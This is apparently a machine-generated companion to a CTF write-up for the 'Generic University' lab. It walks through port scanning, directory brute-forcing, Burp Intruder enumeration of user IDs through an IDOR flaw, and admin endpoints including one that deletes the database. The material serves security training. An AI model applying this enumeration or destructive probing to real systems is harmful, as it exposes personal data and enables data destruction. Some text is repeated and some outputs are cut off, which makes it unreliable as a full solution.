# Generic University

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C73A870FDDC834C0`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Generic University.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Generic%20University.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `idor`
**Platform:** Unknown
**Difficulty:** 

## Description

Start Machine Generic University is an old, prestigious university with a long history dating back to 1066 where it was initially a training program for sheep dogs. Now it's a modern university with an old look. Our classes are very difficult and we aim to stress students out, very few of them pass their courses, but a grade higher than 90% is unheard of in our history. As the motto says "Inflict Pain" Answer the questions below What is the Generic University motto? Lorem Ipsum*

## Concept

Start Machine Generic University is an old, prestigious university with a long history dating back to 1066 where it was initially a training program for sheep dogs. Now it's a modern university with an old look. Our classes are very difficult and we aim to stress students out, very few of them pass their courses, but a grade higher than 90% is unheard of in our history. As the motto says "Inflict Pain" Answer the questions below What is the Generic University motto? Lorem Ipsum*

## Objective

Reproduce the documented solution for Generic University and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enroll today in Generic University
- Basic Recon
- Get an account
- Becoming an admin

## Tools

nmap, gobuster, ffuf, dirb, burpsuite, file, hashcat

## Phases

### analysis: Enroll today in Generic University

Start Machine Generic University is an old, prestigious university with a long history dating back to 1066 where it was initially a training program for sheep dogs. Now it's a modern university with an old look. Our classes are very difficult and we aim to stress students out, very few of them pass their courses, but a grade higher than 90% is unheard of in our history. As the motto says "Inflict Pain" Answer the questions below What is the Generic University motto? Lorem Ipsum*

**Expected:** ┌──(witty㉿kali)-[~/Downloads]
└─$ rustscan -a {target_ip} --ulimit 5500 -b 65535 -- -A -Pn
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: https://discord.gg/GFrQsGy           :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Please contribute more quotes to our GitHub https://github.com/rustscan/rustscan

[~] The config file is expected to be at "/home/witty/.rustscan.toml"
[~] Automatically increasing ulimit value to 5500.
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
Open {target_ip}:22
Open {target_ip}:80
[~] Starting Script(s)
[>] Script to be run Some("nmap -vvv -p {{port}} {{ip}}")

Host discovery disabled (-Pn). All addresses

### recon: Basic Recon

The API is currently in development and many of the API endpoints aren't publically accessible, use basic recon to find these hidden endpoints. Bare in mind this is a RESTful API. Answer the questions below What API endpoint may allow someone to edit a grade? Syntax: [Method] [URL] eg GET /some/route PUT /api/grades* What API endpoint shows all individuals holding accounts? GET /api/users* What API endpoint shows all the possible courses on Generic University? GET /api/classes*

**Expected:** using burp intruder

REQUEST

GET /api/users/§0§ HTTP/1.1  (from 0 to 99 and found from 1 to 7 users)

RESPONSE

HTTP/1.1 200 OK

Date: Fri, 17 Mar 2023 17:32:34 GMT

Server: Apache/2.4.29 (Ubuntu)

Cache-Control: no-cache, private

Set-Cookie: XSRF-TOKEN=<REDACTED_SECRET>; expires=Fri, 17-Mar-2023 19:32:39 GMT; Max-Age=7200; path=/; samesite=lax

Set-Cookie: laravel_session=ey...; expires=Fri, 17-Mar-2023 19:32:39 GMT; Max-Age=7200; path=/; httponly; samesite=lax

Content-Length: 191

Connection: close

Content-Type: application/json

users:

{"id":1,"name":"Javon Moen","email":"johnathon71@rolfson.com","email_verified_at":null,"created_at":"2022-04-06T09:34:55.000000Z","updated_at":"2022-04-06T09:34:55.000000Z","role_id":2}

{"id":2,"name":"Barbara Bauch","email":"pabshire@yahoo.com","email_verified_at":null,"created_at":"2022-04-06T09:34:55.000000Z","updated_at":"2022-04-06T09:34:55.000000Z","role_id":2}

{"id":3,"name":"Muriel Mante","email":"jgerlach@yahoo.com","email_verified_at":null,"c

### analysis: Get an account

Now we have done some basic recon, we will need an account for further testing, can you register an account? Answer the questions below What endpoint lets you create an account? GET /register/* What other endpoint lets you create an account? POST /api/users/* Why doesn't this work? syntax: [action] [function] reset [function] reset password*

**Expected:** ┌──(witty㉿kali)-[~/Downloads]
└─$ gobuster dir -e -k -u http://{target_ip} -w /usr/share/dirb/wordlists/common.txt
===============================================================
Gobuster v3.5
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://{target_ip}
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/dirb/wordlists/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.5
[+] Expanded:                true
[+] Timeout:                 10s
===============================================================
2023/03/17 14:39:12 Starting gobuster in directory enumeration mode
===============================================================
http://{target_ip}/.hta                 (Status: 403) [Size: 277]
http://{target_ip}/.htaccess            (Status: 403) [Size: 277]
http://{target_ip}/.htpassw

### analysis: Becoming an admin

Hacker Noises*, we're in, but what next? Answer the questions below What is the role ID for the Admin role? 1* What HTTP request method allows you to change a user? PUT*

**Expected:** http://{target_ip}/admin

Welcome to the admin dashboard

Security Vulnerabilities

http://{target_ip}/admin/security

vuln: Information disclosure of grades

vuln: Information disclosure of grades

vuln: IDOR on most endpoints

vuln: IDOR on most endpoints

GET /api/admin HTTP/1.1

[{"endpoint":"\/","desc":"Shows this manual"},{"endpoint":"restore","desc":"Restores the database from last manual backup"},{"endpoint":"delete","desc":"deletes everything from the database NO BACKUP"}]

### analysis: Admin Panels

Answer the questions below What is the path of the first admin panel (security vulnerabilities)? /admin/* What is the path of the second admin panel (delete and restore)? /api/admin* What is the request that deletes all the data format: [HTTP method] [path] GET /api/admin/delete* [[hackerNote]]

Documented artifact:
GET /api/admin/restore HTTP/1.1

permission required :(

GET /api/admin/delete HTTP/1.1

permission required :(

using burp

POST /register HTTP/1.1

_token=k..&name=w&email=w%40gmail.com&password=<REDACTED_SECRET>

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Generic University.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Generic%20University.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
